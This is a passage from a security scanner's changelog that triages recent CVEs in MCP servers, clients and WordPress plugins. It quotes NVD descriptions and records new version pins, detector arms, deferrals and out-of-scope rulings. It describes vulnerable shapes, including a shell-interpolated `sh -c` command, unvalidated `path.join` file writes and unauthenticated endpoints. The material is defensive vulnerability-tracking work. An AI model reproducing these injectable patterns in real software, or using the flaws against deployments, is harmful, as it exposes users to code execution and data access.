WordPress plugin for WordPress is vulnerable to Stored Cross-Site Scripting in
versions up to, and including, 3.8.0". All three are wordpress.org plugins (slugs
`bcs-mcp-manager` and `ai-engine`), on neither npm nor PyPI, and no file this
scanner reads states a WordPress plugin's version. Non-pinnable, on the same basis
as the six WordPress MCP plugins before them (#490, #523, #634, #648, #815, #841);
AI Engine is #523's plugin again. The changesets NVD cites end at 1.2.4 and 3.8.1.

**heym (CVE-2026-100858) is out of scope.** NVD: "heym before 0.0.109 contains a
server-side request forgery vulnerability in the Slack, Discord, and Crawler
workflow nodes." heym is published on neither PyPI nor npm (`pip index versions
heym` and `npm view heym` both find nothing). It is a self-hosted workflow platform
that ships as the container image `ghcr.io/heymrun/heym` and compose files, so, as
with Obot, the image tag is the only thing that carries its version. Non-pinnable
today. If the 2026-10-11 decision adds an image-tag reader, heym's image belongs in
it; its advisory, GHSA-39j3-6x3x-8rcr, puts the fix at 0.0.109.

### CVE-2026-103758 (#848) and CVE-2026-101064 (#849): deferred 2026-10-03 (target 2026-10-11)

NVD: "Obot 0.21.1 through 0.24.1 contains an authorization bypass vulnerability
that allows authenticated users to reach MCP servers because the checkUI deny list
omits the /mcp-connect-composite/ route." And CVE-2026-101064: "Obot before v0.23.0
contains a server-side request forgery vulnerability in remote MCP server
registration that allows privileged users to specify arbitrary URLs without
destination validation." The same product as #837 and #842 (2026-10-02 section),
which ships as the container image `ghcr.io/obot-platform/obot` and a Helm chart,
so both are deferred to 2026-10-11 with them. GHSA-jgh3-fggc-mcpm puts
CVE-2026-101064's fix at v0.23.0, which the earlier entry's v0.23.0 already covers.
CVE-2026-103758 is different: GHSA-6fwv-3h4c-37j9 lists `>= 0.21.1, <= 0.24.1` with
no patched version, and releases after 0.24.1 exist (0.25.6, 0.26.1, 0.26.2 on
2026-10-02) without one being named as its fix. Whatever floor the 2026-10-11
decision picks must sit above 0.24.1, or the pin misses #848. #848 and #849 are
closed with this entry as the record.

### CVE-2026-102878 (#847): deferred 2026-10-03 (target 2026-10-17), no upstream fix

NVD: "mcp-chrome-bridge through 1.0.31 contains an origin validation error in the
native-server HTTP API that allows attackers to bypass CORS restrictions." 1.0.31
(2025-12-30) is the newest npm release and v1.0.0 the newest GitHub release, and
the upstream issue NVD cites (hangwin/mcp-chrome#384) is open with no reply. With
no fixed release there is no floor to pin; when one ships, it is an npm pin on
`mcp-chrome-bridge`. Deferred to 2026-10-17 to re-check, and #847 is closed with
this entry as the record.

### CVE-2026-102243 (#850): deferred 2026-10-03 (target 2026-10-17), no upstream fix

NVD: "A vulnerability was identified in MODSetter SurfSense up to 2.0.3. This issue
affects some unknown processing of the file
/api/search-source/connectors/mcp/test of the component MCP Connector
Integration. Such manipulation leads to command injection." And: "The vendor was
contacted early about this disclosure but did not respond in any way." v2.0.3
(2026-09-26) is the newest release, so nothing is fixed. SurfSense is on neither
PyPI nor npm; its compose file pulls `ghcr.io/modsetter/surfsense-backend` at
`${SURFSENSE_VERSION:-latest}`, so a fixed release would still leave only an image
tag to read, the Obot case. Deferred to 2026-10-17 to re-check for a fix, and #850
is closed with this entry as the record.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-55096 | 7.1 | `fast-mcp-telegram` (PyPI) | **New pin** `AAK-MCP-FASTMCPTELEGRAM-CVE-2026-55096-001`: below 0.30.1. `AAK-SSRF-TOCTOU-001` names the class but does not fire on the upstream code, so the CVE is not listed on it (#855). | #853 |
| CVE-2026-104120 | 7.3 | `mcp-server-fetch` (PyPI) | No new rule, no pin: no fixed release. Recorded against `AAK-MCP-SSRF-001`, which fires on the shape. | #851 |
| CVE-2026-19807 | 8.8 | ByteCoreStack MCP Connector for AI Tools (wordpress.org plugin) | **Out of scope**, non-pinnable, quoted above. No npm or PyPI artifact; upgrade the plugin to 1.2.4 or later. | #845 |
| CVE-2026-103068 | 8.8 | ByteCoreStack MCP Connector for AI Tools (wordpress.org plugin) | **Out of scope**, non-pinnable, the plugin in #845. | #846 |
| CVE-2026-96561 | 7.2 | AI Engine (wordpress.org plugin) | **Out of scope**, non-pinnable, quoted above. Upgrade the plugin to 3.8.1 or later. | #852 |
| CVE-2026-100858 | 6.8 | heym (container image `ghcr.io/heymrun/heym`) | **Out of scope**, non-pinnable: on neither PyPI nor npm. Upgrade to 0.0.109 or later. | #854 |

CVE-2026-103758, CVE-2026-101064, CVE-2026-102878 and CVE-2026-102243 have no row: a
row is a coverage claim, and none of them has coverage. CVSS is NVD's CVSS 3.1 score.

Dispositioned at 2026-10-03T11:27:13Z. Unreleased at the time of writing: this
section carries no version label until the next tag stamps it.

## 2026-10-02 (v0.6.11): ten disclosures, one new pin, three more on existing pins, two out of scope, four deferred

The watcher opened ten `cve-response` issues (#833-#837 at 22:16Z on 2026-09-30,
#838-#842 at 05:55Z on 2026-10-01). One gets a new pin. Three fall inside pins that
already existed and are listed on them. Two are out of scope. Four are self-hosted
MCP gateways that ship as container images, and nothing but the image tag carries
their version, so they are deferred with a date. Every description below is quoted
from the NVD API record, read on 2026-10-02.

**pi-llm-wiki (CVE-2026-102911) gets a new pin.** NVD: "A flaw has been found in
zosmaai pi-llm-wiki up to 0.11.7. Affected is an unknown function of the file
mcp/index.ts of the component wiki_capture_source MCP tool. Executing a
manipulation of the argument url can lead to os command injection." The npm
package is `@zosmaai/pi-llm-wiki`, read from the upstream repository's
`package.json`; npm's unscoped `pi-llm-wiki` (0.1.0) is a different author's
project. The fix, `36086703`, replaces
`sh -c "uvx --from 'markitdown[docx,pdf]' markitdown \"${source}\""` in
`extensions/llm-wiki/lib/source-extractors.ts` with an argument list and no shell,
and shipped as 0.11.8 on npm. NVD gives no lower bound, and the shell call is in the
upstream source from 2026-05-11 (`fa666649`), months before 0.11.0, so the new
`AAK-MCP-PILLMWIKI-CVE-2026-102911-001` reports every stated version below 0.11.8.
It needs a stated version, as the mcp-remote pin does: upstream registers the MCP
server by its path inside `node_modules`, which states none. A full `run_scan`
reports it on the 0.11.7 fixture and not on 0.11.8. Rule count 364 -> 365.

**mcp-remote (CVE-2026-51996) is listed on the pin it falls inside.** NVD, in full:
"An issue in geelen mcp-remote 0.1.16 through 0.1.38 allows a remote attacker to
execute arbitrary code via the src/lib/utils.ts and the getServerUrlHash function".
That is the 0.1.16-0.1.38 range `AAK-MCP-REMOTE-CVE-2026-51994-001` already
reports, so the CVE joins its `cve_references` and nothing moves. The advisory NVD
cites (playb0t/mcp-remote-oauth-security F-04) reads differently since its
v1.0.1: MD5-derived names for the per-server OAuth state and token files, "No
token namespace takeover or real-token access was demonstrated", and CVSS "not
applicable to the current evidence". It also says the MD5 naming starts at 0.0.14;
below 0.1.16 the pin reports nothing, which its limitations already say for
CVE-2025-6514.

**OpenClaw (CVE-2026-100587, CVE-2026-100596) sits at the floor already pinned.**
NVD, CVE-2026-100587: "OpenClaw versions before 2026.7.1 fail to properly validate
owner authorization in the Codex computer-use installation command." CVE-2026-100596:
"OpenClaw versions before 2026.7.1 fail to properly authorize non-owner users
executing MCP configuration changes through /mcp set and /mcp unset commands." Their
advisories, GHSA-pjjr-5qhr-5w6r and GHSA-wwx7-573h-pqwc, both read npm `openclaw`
`< 2026.7.1`, patched in 2026.7.1, which is the floor
`AAK-MCP-OPENCLAW-CVE-2026-62195-001` has carried since CVE-2026-100585 raised it. A
stated 2026.6.30 lists both CVEs in its finding and 2026.7.1 is clean. Both
advisories were published on GitHub on 2026-09-11, and NVD on 2026-09-26.

**Obot's quickstart (CVE-2026-101065) is out of scope.** NVD: "In all versions up to
and including commit d7e6970, the Docker quickstart command documented in the README
starts the container listening on 0.0.0.0:8080 with authentication disabled by
default." And: "The fix is documentation-only". There is no version to pin: the
defect is a documented run command, and it mounts `/var/run/docker.sock`. Measured:
the quickstart written as a compose file produces no finding in a full `run_scan`. A
detector for `docker.sock` mounts in MCP platform configs is a new shape, not a CVE
pin, and none is added here.

**MCP Server for WordPress (CVE-2026-96524) is out of scope.** NVD: "The MCP Server
for WordPress  WordPress plugin before 1.8.2 does not correctly verify the WordPress
REST API nonce for cookie-authenticated requests when a condition an attacker can
influence is present". A wordpress.org plugin (AtlasMCP, slug
`ai-workflow-automation-ai-agent-hub`, 1.9.0 today), on neither npm nor PyPI, and no
file this scanner reads states a WordPress plugin's version. Non-pinnable, on the
same basis as the five WordPress MCP plugins before it (#490, #523, #634, #648, #815).

### CVE-2026-79538 (#836) and CVE-2026-79537 (#838): deferred 2026-10-02 (target 2026-10-11)

NVD: "metatool-ai MetaMCP up to and including 2.4.22 is vulnerable to Code Execution
in the internal MCP inspector proxy endpoint GET /mcp-proxy/server/stdio
(createTransport, STDIO branch, routers/mcp-proxy/server.ts)." And CVE-2026-79537:
"metatool-ai MetaMCP through 2.4.22 contains an insecure direct object reference
(IDOR) in the MCP transport session dispatch." MetaMCP is a
self-hosted gateway that ships as the container image
`ghcr.io/metatool-ai/metamcp`, which its compose file pulls at `:latest`. Its root
`package.json` is `private: true`, and npm's `@metamcp/mcp-server-metamcp` is a
separate client proxy from another repository (0.6.5, last published 2025-05-28),
so a pin on it would report the wrong product. v2.4.22 (2025-12-19) is the newest
GitHub release; the `v2.5.x-docker-per-mcp` tags are not releases, and nothing says
they fix either CVE. The only versioned artifact is the image tag, and this
repository has no image-tag detector. Both are deferred to 2026-10-11 for that
reason, and #836 and #838 are closed with this entry as the record.

### CVE-2026-101084 (#837) and CVE-2026-101062 (#842): deferred 2026-10-02 (target 2026-10-11)

NVD: "obot versions before v0.21.1 fail to enforce Access Control Rules on the
/mcp-connect endpoint, allowing any authenticated user to connect to restricted MCP
servers if they possess the server ID." Fixed in v0.21.1 (2026-05-07). And
CVE-2026-101062: "Obot before v0.23.0 (affected versions <= v0.22.1) running with
OBOT_SERVER_ENABLE_AUTHENTICATION=true exposes OAuth dynamic client registration
without authentication and without any restriction on the redirect URIs a client may
register." Fixed in v0.23.0 (2026-06-17), which covers both ranges. Obot ships
as the container image `ghcr.io/obot-platform/obot` and a Helm chart; it is a Go
application, not a package. npm's `obot` is an empty 2018 placeholder and PyPI's
`obot` is an unrelated bot library. The version a deployment runs is its image tag,
and this repository has no image-tag detector. Both are deferred to 2026-10-11 on
the same basis as #836, and #837 and #842 are closed with this entry as the record.
CVE-2026-103758 (#848) and CVE-2026-101064 (#849) joined this deferral on
2026-10-03 (see that section); #848 runs through 0.24.1 with no fixed release named.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-102911 | 9.9 | `@zosmaai/pi-llm-wiki` (npm) | **New pin** `AAK-MCP-PILLMWIKI-CVE-2026-102911-001`: below 0.11.8, reported only where a version is stated. | #833 |
| CVE-2026-51996 | 9.8 | `mcp-remote` (npm) | No new rule, no new pin. Same 0.1.16-0.1.38 range; recorded against `AAK-MCP-REMOTE-CVE-2026-51994-001`. The advisory NVD cites was corrected to hardening, quoted above. | #834 |
| CVE-2026-100587 | 8.8 | `openclaw` (npm) | No new rule, no new pin. `< 2026.7.1` per GHSA-pjjr-5qhr-5w6r, the existing floor; recorded against `AAK-MCP-OPENCLAW-CVE-2026-62195-001`. | #839 |
| CVE-2026-100596 | 8.8 | `openclaw` (npm) | No new rule, no new pin. `< 2026.7.1` per GHSA-wwx7-573h-pqwc; recorded against the same pin. | #840 |
| CVE-2026-101065 | 9.8 | Obot quickstart (a documented `docker run`) | **Out of scope**, quoted above. No version to pin; the fix is documentation-only. | #835 |
| CVE-2026-96524 | 8.8 | MCP Server for WordPress (wordpress.org plugin) | **Out of scope**, non-pinnable, quoted above. No npm or PyPI artifact; upgrade the plugin to 1.8.2 or later. | #841 |

CVE-2026-79538, CVE-2026-79537, CVE-2026-101084 and CVE-2026-101062 have no row: a
row is a coverage claim, and none of them has coverage. CVSS and CWE are from the NVD
API.

Dispositioned at 2026-10-02T11:07:33Z. Unreleased at the time of writing: this
section carries no version label until the next tag stamps it.

## 2026-09-30 (v0.6.11): ten disclosures and both deferrals closed, one pin widened, five more at existing floors, two arms on existing rules, three out of scope

The watcher opened ten `cve-response` issues on 2026-09-27 (#821-#825 at 16:58Z,
#827-#831 at 21:21Z). Seven sit on pins that already existed: one needed its range
widened, six were already reported. Three are out of scope. The two deferrals from
2026-09-27 (#810, #816) close with arms on existing rules, each measured on the
upstream code. No rule was added; the count stays 364. Every description below is
quoted from the NVD API record, read on 2026-09-30.

**`mcp-remote` (CVE-2026-51995, CVE-2026-51997) widens the pin CVE-2026-51994
opened.** NVD, CVE-2026-51995: "An issue in geelen mcp-remote 0.1.32 through 0.1.38
allows a remote attacker to obtain sensitive information via the
src/lib/authorization-server-metadata.ts, src/lib/utils.ts components". The
advisory it cites (playb0t/mcp-remote-oauth-security, F-02) is a blind SSRF: the
authorization-server origin comes from server-controlled metadata and
`/.well-known/oauth-authorization-server` is fetched from it unvalidated. That is
the existing pin's range exactly. NVD, CVE-2026-51997: "An issue in geelen
mcp-remote 0.1.16 through 0.1.38 allows a remote attacker to execute arbitrary code
via the open() functions". The advisory it cites (F-08) describes something
narrower than code execution: the URL check 0.1.16 added for CVE-2025-6514 accepts
any HTTP(S) URL, so loopback, private and metadata destinations reach the browser
launch, "Confirmed by source and dependency review". Either way its range starts at
0.1.16, below the pin's 0.1.32, so `AAK-MCP-REMOTE-CVE-2026-51994-001` now fires on
0.1.16-0.1.38 and cites all three. It still needs a stated version and still makes
no claim past 0.1.38. Versions before 0.1.16 carry CVE-2025-6514, which no rule here
reports; the rule's limitations say so.

**Four more `mcp-atlassian` advisories sit at the 0.22.0 floor.** Each NVD record
says "This issue is fixed in version 0.22.0" and cites commit
`b041733473f95119dd539542a43c280737a8e460`, the fix behind the eight before them.
Re-measured on 2026-09-30 with a full `run_scan`:
`AAK-MCP-ATLASSIAN-CVE-2026-73498-001` at `mcp-atlassian==0.21.1`, nothing at
`==0.22.0`. Recorded against that pin only.

**CKAN MCP Server (CVE-2026-61612) was already reported.** NVD: "Prior to version
0.4.108, the SSRF guard `validateServerUrl` (added for CVE-2026-33060, extended for
CVE-2026-53509) validates only the hostname string and never resolves DNS." Fixed in
0.4.108, below the 0.4.112 floor of `AAK-MCP-CKAN-CVE-2026-73846-001`, which fires at
0.4.107 and is silent at 0.4.112. npm's `@aborruso/ckan-mcp-server` is the
`ondata/ckan-mcp-server` repository the advisory names.

**OpenWA (CVE-2026-91161) is out of scope.** NVD: "the GET
/api/sessions/{sessionId}/groups/{groupId}/invite-code endpoint and the
GroupGetInviteCode MCP tool have no OPERATOR role requirement". A role check in a
self-hosted gateway's own server. The gateway's `package.json` is `private: true`
and it is on neither npm nor PyPI; npm's `@rmyndharis/openwa` is its client SDK
(0.1.0-0.5.0), versioned apart from the gateway's 0.23.x, so a pin on it would
report the wrong thing. No file this scanner reads states the gateway's version.

**MaxKB (CVE-2026-77519) is out of scope** on the same basis as CVE-2026-77521
(#773). NVD: "the /chat/api/mcp authentication path looks up an ApplicationApiKey
using only its secret and active status, without enforcing the is_permanent and
expire_time checks used by the standard chat API." A runtime check in MaxKB's own
backend, and MaxKB is on neither PyPI nor npm.

**GitLab (CVE-2026-92874) is out of scope.** NVD: "GitLab has remediated an issue in
GitLab CE/EE ... that under certain conditions could have allowed an authenticated
user with an MCP-scoped token to perform actions beyond the intended scope of that
token due to improper authorization checks." GitLab's own MCP endpoint is part of the
GitLab instance and is fixed by upgrading it; nothing in a repository states the
instance's version. That is the runZero precedent (CVE-2026-81846).
`AAK-MCP-GITLAB-ZEREIGHT-CVE-2026-61560-001` pins `@zereight/mcp-gitlab`, a
third-party MCP server for GitLab and a different product, so it covers none of this.

**The 2026-09-27 deferrals close.** CVE-2026-93965 (#810, SxDevOps):
`AAK-MCP-STDIO-CMD-INJ-001` gains the Python launcher arm the deferral named,
`subprocess.Popen`, `subprocess.run` or `asyncio.create_subprocess_exec` over
`shlex.split()` of a stored MCP server's command with no executable allowlist
between the split and the spawn. On the full upstream `backend/aiops/services.py`
(16,403 lines) it reports line 14168, the `Popen`, at `1d707ff8` and nothing at the
fix, `2b4bf858`; the only other finding on either version is the entropy hit the
deferral recorded. CVE-2026-94031 (#816, nexus-mcp):
`AAK-SHELL-QUOTED-INTERP-001`'s JavaScript arm gains both hops the deferral named, a
command built in a local variable, which the rule text had always claimed, and one
call from a tool handler into a method defined in another file, matched by name. On
the upstream tree at `aed0026e` (84 files) it reports `src/auth/browser.ts:63`, the
`exec`, and names `src/tools/reauth.ts:42` as the handler; the two `oauth.ts`
findings the deferral recorded are unchanged. Upstream has shipped no fix, so the
negative fixture is the usual one, `execFile` with an argv list. Old against new over
`modelcontextprotocol/servers`, `python-sdk` and `typescript-sdk`: neither arm adds or
removes a finding.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-51995 | 7.5 | `mcp-remote` (npm) | No new rule, no new pin. Same 0.1.32-0.1.38 range as CVE-2026-51994; recorded against `AAK-MCP-REMOTE-CVE-2026-51994-001`. | #821 |
| CVE-2026-51997 | 8.8 | `mcp-remote` (npm) | **Range widened**: `AAK-MCP-REMOTE-CVE-2026-51994-001` now starts at 0.1.16, not 0.1.32. Reported only where a version is stated. | #827 |
| CVE-2026-77250 | 6.1 | `mcp-atlassian` | No new rule, no new pin. NVD: "OAuthConfig writes a plaintext fallback file containing access and refresh tokens under the user's .mcp-atlassian directory using process-default permissions." Fixed 0.22.0; covered by `AAK-MCP-ATLASSIAN-CVE-2026-73498-001`. | #822 |
| CVE-2026-77265 | 5.9 | `mcp-atlassian` | No new rule, no new pin. NVD: "An unauthenticated caller can use a DNS-rebinding hostname that returns a public address during validation and an internal address during connection". Fixed 0.22.0; covered by the pin. | #823 |
| CVE-2026-77268 | 5.5 | `mcp-atlassian` | No new rule, no new pin. NVD: "the OAuth fallback token directory and JSON file are created without explicit owner-only modes." Fixed 0.22.0; covered by the pin. | #825 |
| CVE-2026-77272 | 5.4 | `mcp-atlassian` | No new rule, no new pin. NVD: "the OAuth error query parameter is passed to CallbackHandler._send_response in oauth_setup.py and interpolated into an HTML page without escaping." Fixed 0.22.0; covered by the pin. | #830 |
| CVE-2026-61612 | 5.7 | `@aborruso/ckan-mcp-server` (npm) | No new rule, no new pin. Fixed 0.4.108, below the 0.4.112 floor; covered by `AAK-MCP-CKAN-CVE-2026-73846-001`. | #824 |
| CVE-2026-93965 | 6.6 | SxDevOps (no registry artifact) | **Arm added** to `AAK-MCP-STDIO-CMD-INJ-001`: a Python launcher spawning `shlex.split()` of a stored MCP server's command with no executable allowlist. Closes the 2026-09-27 deferral. | #810 |
| CVE-2026-94031 | 6.3 | nexus-mcp (no registry artifact) | **Arm extended**: `AAK-SHELL-QUOTED-INTERP-001` follows a JavaScript command through a local variable and one call into another file. Closes the 2026-09-27 deferral. | #816 |
| CVE-2026-91161 | 6.4 | OpenWA gateway (no registry artifact) | **Out of scope**, quoted above. A role check in the gateway's own server; its npm SDK is versioned apart from it. Fixed 0.23.5. | #828 |
| CVE-2026-77519 | 5.4 | MaxKB (no registry artifact) | **Out of scope**, quoted above. A runtime check in the vendor's backend, on neither PyPI nor npm. NVD names no fixed version. | #829 |
| CVE-2026-92874 | 5.4 | GitLab CE/EE (the instance) | **Out of scope**, quoted above. Fixed server-side in 19.2.7, 19.3.3 and 19.4.1; the `@zereight/mcp-gitlab` pin is a different product. | #831 |

CVSS and CWE are from the NVD API. CVE-2026-93965 and CVE-2026-94031 keep their
2026-09-27 deferral entries below as the record of the gap.

Dispositioned at 2026-09-30T19:00:00Z. Unreleased at the time of writing: this
section carries no version label until the next tag stamps it.

## 2026-09-27 (v0.6.10): ten disclosures, two new pins, one floor raised, four more at an existing floor, one out of scope and two deferrals

The watcher opened ten `cve-response` issues on 2026-09-26 (#808-#812 at
16:23Z, #813-#817 at 21:10Z). Two get new pins and one raises an existing
pin's floor. Four are `mcp-atlassian` advisories at the floor that already
holds. One is a WordPress plugin, out of scope on the same basis as four before
it. Two need a detector shape this repository does not have, so they are
deferred with a date. Every description below is quoted from the NVD API record,
read on 2026-09-27; the GitHub advisory and the npm registry were read wherever
a range or a fix version had to be settled.

**`mcp-remote` (CVE-2026-51994) is pinned to the advisory's range exactly, and
only where a version is stated.** NVD: "mcp-remote versions 0.1.32 through
0.1.38 are vulnerable to Server-Side Request Forgery (SSRF) via the
resource_metadata URL extracted from a remote MCP server's WWW-Authenticate
header". The advisory it cites (playb0t/mcp-remote-oauth-security, F-01)
reconfirmed the flaw against 0.1.38 and names no fixed release. Upstream
publishes no security advisory, and no commit since 0.1.38 describes a
destination policy for OAuth discovery. Releases resumed on 2026-08-21 with
0.1.39 and reach 0.14.3, none of them tested. So the new
`AAK-MCP-REMOTE-CVE-2026-51994-001` fires on 0.1.32-0.1.38 and makes no claim
about anything later. It deliberately does not fire on an unpinned
`npx mcp-remote` either: the pin table reads a missing version as exposed, and
an unpinned `npx` resolves to the newest release, so that default would put a
CRITICAL on a large share of all MCP configs for a version nobody has shown to
be vulnerable.

**OpenClaw (CVE-2026-100585) raises an existing floor.** NVD: "OpenClaw (npm
package `openclaw`) before 2026.7.1 fails to enforce the owner-only
authorization requirement for Claude Code permission prompts delivered through
the MCP channel bridge." GHSA-p5g8-m35v-7m82 scopes it `< 2026.7.1` with no
lower bound, which the 2026.5.20 lower bound kept for CVE-2026-62195 does not
survive. `AAK-MCP-OPENCLAW-CVE-2026-62195-001` now fires below 2026.7.1 — the
same package-and-rule move the langflow and `@apify/actors-mcp-server` pins
made. npm's 2026.6.x patch line, up to 2026.6.35, is exposed and now reported.

**Kimi Code (CVE-2026-95660) is a client, pinned like `cline` and
`codewhale`.** NVD: "The affected element is an unknown function of the file
agent-core-v2/src/agent/mcp/config-loader.ts of the component MCP Configuration
Loader. The manipulation results in os command injection." And: "Upgrading to
version 0.31.1 is sufficient to fix this issue." The fix adds a trust prompt
before a workspace's `.mcp.json` servers are spawned. `@moonshot-ai/kimi-code`
0.31.1 is on npm, so the new `AAK-MCP-KIMICODE-CVE-2026-95660-001` pins it; most
installs are global and leave no manifest, which the rule's limitations say.

**The four `mcp-atlassian` advisories close the 2026-09-22 wave.** Each NVD
record says "This issue is fixed in version 0.22.0" and cites commit
`b041733473f95119dd539542a43c280737a8e460`. Re-measured on 2026-09-27: a full
`run_scan` reports `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` at
`mcp-atlassian==0.21.1` and nothing at `==0.22.0`. Recorded against that pin
only.

**WSP MCP (CVE-2026-93529) is out of scope.** NVD, in full: "Contributor Broken
Access Control in WSP MCP &#8211; AI Agents Connector <= 2.7.0 versions." A
wordpress.org plugin: the name resolves on neither npm nor PyPI (both 404),
this repository has no PHP analysis and no WordPress manifest reader, and the
four WordPress MCP plugins before it were recorded out of scope on that basis
(#490, #523, #634, #648). wordpress.org lists 2.7.1 as the release after 2.7.0.

### CVE-2026-93965 (#810): deferred 2026-09-27 (target 2026-10-11)

NVD: "Affected is the function subprocess.Popen of the file
backend/aiops/services.py of the component MCP STDIO Server Management. This
manipulation of the argument endpoint_or_command causes command injection."
SxDevOps is an application, not a package: a DevOps web app whose AIOps module
stores an MCP server's `endpoint_or_command` and, for a STDIO server, splits it
with `shlex.split` and starts it. The fix (`2b4bf858`) adds an executable
allowlist (`MCP_ALLOWED_STDIO_EXECUTABLES = {'npx', 'swmcp'}`), rejects shell
metacharacters, and blocks `PATH` / `LD_PRELOAD`-style keys in the server's
environment.

Nothing covers it today, and that was measured: a full `run_scan` of the
upstream `backend/aiops/services.py` at the fix's parent (`1d707ff8`) reports
one unrelated entropy finding and nothing on the launcher. The registry's STDIO
command-injection rules follow a configured command into the MCP SDKs' own
launchers (`StdioServerParameters`, `StdioClientTransport`); a raw
`subprocess.Popen` over a stored command string is a shape none of them read.
The target is a Python arm for that launcher shape, with fixtures cut from this
file. SxDevOps publishes no package, so there is nothing to pin.

### CVE-2026-94031 (#816): deferred 2026-09-27 (target 2026-10-11)

NVD: "Affected by this issue is the function child_process.exec of the file
src/auth/browser.ts of the component nexus_reauth MCP tool. The manipulation of
the argument url results in command injection." The flow crosses files: the
`nexus_reauth` handler in `src/tools/reauth.ts` passes its `url` argument to
`BrowserSessionManager.reauth()` in `src/auth/browser.ts`, which interpolates
it into `open "${loginUrl}"` and hands that to `exec`.

Measured on the upstream tree at `aed0026e`: `AAK-TAINT-001` fires on a
different `exec`, in `src/auth/oauth.ts:272`, only because an HTML title in that
file says "Nexus MCP" and that is what the TypeScript pattern scanner's
MCP-server gate matched. Nothing fires in `src/auth/browser.ts`, which carries
no MCP marker at all, and a finding on the wrong line is not coverage. The
target is a TypeScript arm that follows a tool handler's argument into a method
defined in another file and reports the shell sink there. The project ships
rolling releases and no package, so there is nothing to pin.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-51994 | 9.1 | `mcp-remote` (npm) | **New pin** `AAK-MCP-REMOTE-CVE-2026-51994-001`: 0.1.32-0.1.38, reported only where a version is stated. | #808 |
| CVE-2026-100585 | 8.0 | `openclaw` (npm) | **Floor raised** 2026.6.6 -> 2026.7.1 on `AAK-MCP-OPENCLAW-CVE-2026-62195-001`, lower bound dropped (GHSA: `< 2026.7.1`). | #809 |
| CVE-2026-77252 | 6.5 | `mcp-atlassian` | No new rule, no new pin. NVD: "caller-supplied projects_filter and spaces_filter arguments can replace administrator-configured allowlists". Fixed 0.22.0, this pin's floor; recorded against `AAK-MCP-ATLASSIAN-CVE-2026-73498-001`. | #811 |
| CVE-2026-77270 | 6.5 | `mcp-atlassian` | No new rule, no new pin. NVD: "the Jira and Confluence attachment upload tools treat caller-controlled file_path values as trusted server-local paths." Fixed 0.22.0; covered by the pin. | #812 |
| CVE-2026-77266 | 6.5 | `mcp-atlassian` | No new rule, no new pin. NVD: "upload_attachment accepts absolute paths and traversal sequences without constraining the resolved path to the server workspace." Fixed 0.22.0; covered by the pin. | #813 |
| CVE-2026-77269 | 6.5 | `mcp-atlassian` | No new rule, no new pin. NVD: "the remediation for CVE-2026-27825 protects download destinations but does not constrain source paths used by attachment uploads." Fixed 0.22.0; covered by the pin. | #814 |
| CVE-2026-93529 | 6.5 | WSP MCP - AI Agents Connector (wordpress.org plugin) | **Out of scope**, quoted above. No npm or PyPI artifact and no PHP analysis here. Upgrade the plugin to 2.7.1 or later. | #815 |
| CVE-2026-95660 | 6.3 | `@moonshot-ai/kimi-code` (npm) | **New pin** `AAK-MCP-KIMICODE-CVE-2026-95660-001`: below 0.31.1. | #817 |

CVE-2026-93965 and CVE-2026-94031 have no row: a row is a coverage claim, and
neither has coverage yet. CVSS and CWE are from the NVD API.

Dispositioned at 2026-09-27T13:59:29Z. Unreleased at the time of writing: this
section carries no version label until the next tag stamps it.

## 2026-09-26 (v0.6.9): ten disclosures, eight on the package the last batch closed, one runtime gap and one deferral

The watcher opened ten `cve-response` issues on 2026-09-25 (#781-#785 at
11:51Z, #786-#790 at 17:11Z). **No new rule and no new pin.** Eight are
`mcp-atlassian` advisories fixed by the same commit as the last batch, one is a
runtime defect inside a proprietary product, and one needs a detector shape this
repository does not have, so it is deferred with a date rather than given a rule
today. Every description below is quoted from the NVD API record, read on
2026-09-26, not from the issue title.

**The eight `mcp-atlassian` advisories are the rest of the 2026-09-22 wave.**
Each NVD record ends "This issue is fixed in version 0.22.0", and each cites
commit `b041733473f95119dd539542a43c280737a8e460`, the one that closed
#774-#777. 0.22.0 is the floor `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` has
carried since the 2026-09-14 wave, and that was measured rather than assumed: a
full `run_scan` of the CVE-2026-73498 fixtures reports the pin at
`mcp-atlassian==0.21.1` and nothing at `==0.22.0`. Every affected version
already fires and no floor moves. Each CVE is recorded against that pin only.
Some have an obvious shape elsewhere in the registry (the two SSRF variants,
the unauthenticated header-selected host), and none is claimed there: no fixture
was built for them, and a coverage claim in a scanner has to be a measured one.

**CVE-2026-18875 (IBM Financial Transaction Manager) is out of scope**, and the
clause is the reason: "vulnerable to RAG poisoning via unauthenticated runbook
upsert (CWE-74) in the FTM AI agent server (api.vectordb.runbooks.js:51)". That
file ships inside IBM's product. It is in no repository a customer would scan,
and FTM is not a registry package, so it cannot be pinned either. The registry
was checked for a nearest shape rather than assumed empty:
`AAK-IPI-WILD-CORPUS-001` is about injection payloads committed to a repository,
and `AAK-MCP-HTTP-NOAUTH-SERVER-001` about an unauthenticated endpoint in MCP
server code the user ships. Neither describes a vendor's own upsert route.

### CVE-2026-94044 (#787): deferred 2026-09-26 (target 2026-10-10), closed the same day

NVD, quoted in full: "A vulnerability was identified in 03-lovepreetSingh MCP up
to f95d035c5317fad81af9828286631053ccb23546. This issue affects the function
create_file of the file app/api/mcp/route.ts. Such manipulation of the argument
filePath/content leads to path traversal. The attack can be launched remotely.
The exploit is publicly available and might be used. This product does not use
versioning. This is why information about affected and unaffected releases are
unavailable. The project was informed of the problem early through an issue
report but has not responded yet."

The upstream file at that commit is a Next.js MCP handler
(`@vercel/mcp-adapter`) whose `read_file`, `create_file` and `edit_file` tools
each build `path.join(UPLOAD_DIR, filePath)` and pass it to `fs.readFile` or
`fs.writeFile` with no containment check. `AAK-MCP-015` names the class and does
not fire, which was measured: a full `run_scan` of the upstream file reports
nothing on `route.ts`. Its matcher wants the request value as the direct first
argument of `open` or `fs.readFile(Sync)`, so a `path.join` into an intermediate
variable, the commonest form of this bug, never matches, and `fs.writeFile` is
not in its sink list at all. The package is `private` in its `package.json`, so
there is no version to pin.

So the CVE is **not** added to `AAK-MCP-015`. #787 is labelled `cve-deferred`
with a target of 2026-10-10, for a TypeScript tool-handler arm that follows the
path through `path.join` to a read or write sink.

**Closed the same day, ahead of its target.** `AAK-MCP-015` gains that arm: it
follows a name a tool handler destructures (`async ({ filePath }) =>`) through
